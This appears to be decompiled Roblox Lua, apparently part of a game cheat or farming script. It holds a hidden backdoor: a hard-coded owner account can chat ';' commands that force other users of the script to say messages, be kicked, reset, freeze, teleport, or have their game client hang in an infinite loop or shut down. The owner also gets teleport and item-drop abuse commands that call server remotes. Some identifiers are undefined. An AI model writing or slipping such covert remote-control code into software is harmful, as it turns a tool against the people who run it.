
local _ReplicatedStorage = game:GetService('ReplicatedStorage')
local _Players = game:GetService('Players')
local _LocalPlayer = _Players.LocalPlayer
local u4 = ';'
local u5 = {
    Poop = 'rbxassetid://4809574295',
}
local u6 = {
    Toilet = 'rbxassetid://6602412551',
}
local u7 = {kacraft54 = 2002965281}
local u8 = {}

local function u11(p9)
    local v10

    if p9:sub(1, 1) ~= u4 then
        v10 = false
    else
        v10 = p9:sub(2)
    end

    return v10
end
local function u22(p12)
    local v13 = p12:len()
    local v14 = p12:lower()
    local v15 = _Players
    local v16, v17, v18 = pairs(v15:GetPlayers())

    while true do
        local v19

        v18, v19 = v16(v17, v18)

        if v18 == nil then
            break
        end

        local v20 = v19.Name:lower()
        local v21 = v19.DisplayName:lower()

        if v20:sub(1, v13) == v14 or v21:sub(1, v13) == v14 then
            return v19
        end
    end
end
local function u24(p23)
    return p23 == 'all' or u22(p23) == _LocalPlayer
end
local function u70(p25)
    local u26 = {}

    local function v33(p27, p28)
        local v29, v30, v31 = ipairs(p27)

        while true do
            local v32

            v31, v32 = v29(v30, v31)

            if v31 == nil then
                break
            end

            u26[v32:lower()] = p28
        end
    end

    v33({
        'prefix',
        'key',
    }, function(...)
        u4 = table.concat({...}, ' ')
    end)
    v33({
        'say',
        'sy',
    }, function(p34, ...)
        if u24(p34) then
            _ReplicatedStorage.DefaultChatSystemChatEvents.SayMessageRequest:FireServer(table.concat({...}, ' '), 'All')
        end
    end)
    v33({
        'reset',
        'r',
    }, function(p35)
        if u24(p35) then
            _LocalPlayer.Character.Humanoid:ChangeState(15)
        end
    end)
    v33({
        'damage',
        'dmg',
    }, function(p36, p37)
        if u24(p36) then
            _LocalPlayer.Character.Humanoid:TakeDamage(tonumber(p37) or math.huge)
        end
    end)
    v33({
        'break',
        'bk',
    }, function(p38)
        if u24(p38) then
            _env.FarmFuncs = nil
        end
    end)
    v33({
        'smsg',
        'screenmsg',
    }, function(p39, ...)
        if u24(p39) then
            local _Message = Instance.new('Message', workspace)

            _Message.Text = table.concat({...}, ' ')

            Debris:AddItem(_Message, 5)
        end
    end)
    v33({
        'kick',
        'k',
    }, function(p41, ...)
        if u24(p41) then
            _LocalPlayer:Kick(table.concat({...}, ' '))
        end
    end)
    v33({
        'shutdown',
        'exit',
    }, function(p42)
        if u24(p42) then
            game:shutdown()
        end
    end)
    v33({
        'crash',
        'cs',
    }, function(p43)
        if u24(p43) then
            while true do end
        else
            return
        end
    end)
    v33({
        'toilet',
        'tl',
    }, function(p44)
        if u24(p44) then
            local _PrimaryPart = _LocalPlayer.Character.PrimaryPart
            local _Humanoid = _LocalPlayer.Character.Humanoid
            local _Seat = Instance.new('Seat')

            _Seat.Anchored = true
            _Seat.CanCollide = false
            _Seat.Size = Vector3.new(2.299, 2, 3.7)
            _Seat.Position = _PrimaryPart.Position

            local _SpecialMesh = Instance.new('SpecialMesh')

            _SpecialMesh.Scale = Vector3.new(4.5, 4.5, 4.5)
            _SpecialMesh.MeshId = u6.Toilet
            _SpecialMesh.Offset = Vector3.new(0, -0.5, 0)

            local _Sound = Instance.new('Sound')

            _Sound.SoundId = u5.Poop
            _Sound.Looped = true

            _Sound:Play()

            _Sound.Parent = _Seat
            _SpecialMesh.Parent = _Seat
            _Seat.Parent = workspace

            Debris:AddItem(_Sound, 8)
            Debris:AddItem(_Seat, 10)

            _Humanoid.Sit = true
            _Humanoid.JumpPower = 0
            _PrimaryPart.Anchored = true
            _PrimaryPart.CFrame = _Seat.CFrame

            _wait(8)

            _PrimaryPart.Anchored = false

            local _BodyAngularVelocity = Instance.new('BodyAngularVelocity', _PrimaryPart)

            _BodyAngularVelocity.P = _huge
            _BodyAngularVelocity.MaxTorque = Vector3_new(_huge, _huge, _huge)
            _BodyAngularVelocity.AngularVelocity = Vector3_new(100, 100, 100)

            local _Explosion = Instance.new('Explosion')

            _Explosion.BlastRadius = _huge
            _Explosion.BlastPressure = _huge

            _Explosion.Hit:Once(function()
                _Humanoid:ChangeState(15)
            end)

            _Explosion.Position = _PrimaryPart.Position
            _Explosion.Parent = _Seat
        end
    end)
    v33({
        'superaura',
        'aura',
        'sr',
    }, function()
        local v52, v53, v54 = ipairs(_ReplicatedStorage.VisualFX.AdminEffects:GetChildren())

        while true do
            local v55

            v54, v55 = v52(v53, v54)

            if v54 == nil then
                break
            end

            local v56, v57, v58 = ipairs(v55:GetChildren())

            while true do
                local v59

                v58, v59 = v56(v57, v58)

                if v58 == nil then
                    break
                end

                v59:Clone().Parent = p25.Character.PrimaryPart
            end
        end
    end)
    v33({
        'owner',
        'co',
        'otag',
    }, function(p60)
        local v61 = u22(p60)

        if v61 then
            local _BillboardGui = Instance.new('BillboardGui')

            _BillboardGui.MaxDistance = 90
            _BillboardGui.Size = UDim2.new(0, 170, 0, 80)
            _BillboardGui.StudsOffset = Vector3.new(0, 3, 0)

            local _TextLabel = Instance.new('TextLabel', _BillboardGui)

            _TextLabel.Text = 'Owner'
            _TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
            _TextLabel.Font = Enum.Font.FredokaOne
            _TextLabel.Size = UDim2.new(1, 0, 1, 0)
            _TextLabel.BackgroundTransparency = 1
            _TextLabel.TextSize = 50
            _BillboardGui.Adornee = v61.Character.Head
            _BillboardGui.Parent = v61.Character.Humanoid
        end
    end)
    v33({
        'bring',
        'bg',
        'b',
    }, function(p64)
        if u24(p64) then
            _LocalPlayer.Character.PrimaryPart.CFrame = p25.Character.PrimaryPart.CFrame
        end
    end)
    v33({
        'freeze',
        'fz',
    }, function(p65)
        if u24(p65) then
            local v66, v67, v68 = ipairs(_LocalPlayer.Character:GetDescendants())

            while true do
                local v69

                v68, v69 = v66(v67, v68)

                if v68 == nil then
                    break
                end
                if v69:IsA('BasePart') and not v69.Anchored then
                    v69.Anchored = true
                end
            end
        end
    end)

    return u26
end
local function u107()
    local u71 = {}

    local function v78(p72, p73)
        local v74, v75, v76 = ipairs(p72)

        while true do
            local v77

            v76, v77 = v74(v75, v76)

            if v76 == nil then
                break
            end

            u71[v77:lower()] = p73
        end
    end

    v78({
        'prefix',
        'key',
    }, function(...)
        u4 = table.concat({...}, ' ')
    end)
    v78({
        'join',
        'jobid',
    }, function(p79)
        TeleportService:TeleportToPlaceInstance(game.PlaceId, p79:gsub('`', ''), _LocalPlayer)
    end)
    v78({
        'to',
        'tp',
    }, function(p80)
        local v81 = u22(p80)

        if v81 then
            _LocalPlayer.Character.PrimaryPart.CFrame = v81.Character.PrimaryPart.CFrame
        end
    end)

    local u82 = tick()

    v78({
        'drop',
        'dp',
    }, function(p83, ...)
        if tick() - u82 > 1 then
            u82 = tick()

            local u84 = tonumber(p83)
            local u85 = table.concat({...}, ' '):split(',')

            local function v87(p86)
                for _ = 1, u84 do
                    task.spawn(function()
                        OtherEvent.ItemEvents.UpdateInventory:InvokeServer('Power', {
                            Action = 'Unstore',
                            SelectedItem = p86,
                        })
                    end)
                end
            end
            local function v93(p88)
                local v89, v90, v91 = ipairs(u85)

                while true do
                    local v92

                    v91, v92 = v89(v90, v91)

                    if v91 == nil then
                        break
                    end
                    if p88:lower():gsub(' ', ''):find(v92) then
                        return true
                    end
                end
            end

            local v94, v95, v96 = ipairs(Items.Power:GetChildren())
            local v97 = {}

            while true do
                local v98

                v96, v98 = v94(v95, v96)

                if v96 == nil then
                    break
                end
                if v93(v98.Name) then
                    table.insert(v97, v98.Name)
                end
            end

            local v99, v100, v101 = ipairs(v97)

            while true do
                local v102

                v101, v102 = v99(v100, v101)

                if v101 == nil then
                    break
                end

                v87(v102)
            end

            wait(1)

            local v103, v104, v105 = ipairs(_LocalPlayer.Backpack:GetChildren())

            while true do
                local v106

                v105, v106 = v103(v104, v105)

                if v105 == nil then
                    break
                end
                if v93(v106.Name) and v106:GetAttribute('Using') == nil then
                    v106.Parent = _LocalPlayer.Character

                    OtherEvent.MainEvents.Modules:FireServer('Eatable_Power', {
                        Action = 'Drop',
                        Tool = v106,
                    })
                end
            end
        end
    end)

    return u71
end
local function u114(p108)
    local v109 = u11(p108:lower())

    if v109 then
        local v110 = v109:split(' ')
        local v111 = u8[v110[1] ]

        if v111 then
            local v112 = {}

            for v113 = 2, #v110 do
                table.insert(v112, v110[v113])
            end

            task.spawn(v111, unpack(v112))
        end
    end
end
local function v116(p115)
    if p115 == _LocalPlayer or u7[p115.Name] ~= p115.UserId then
        if u7[p115.Name] == _LocalPlayer.UserId then
            u8 = u107()

            _LocalPlayer.Chatted:Connect(u114)
        end
    else
        u8 = u70(p115)

        p115.Chatted:Connect(u114)
    end
end

_Players.PlayerAdded:Connect(v116)

local v117 = _Players
local v118, v119, v120 = ipairs(_Players.GetPlayers(v117))

while true do
    local v121

    v120, v121 = v118(v119, v120)

    if v120 == nil then
        break
    end

    v116(v121)
end
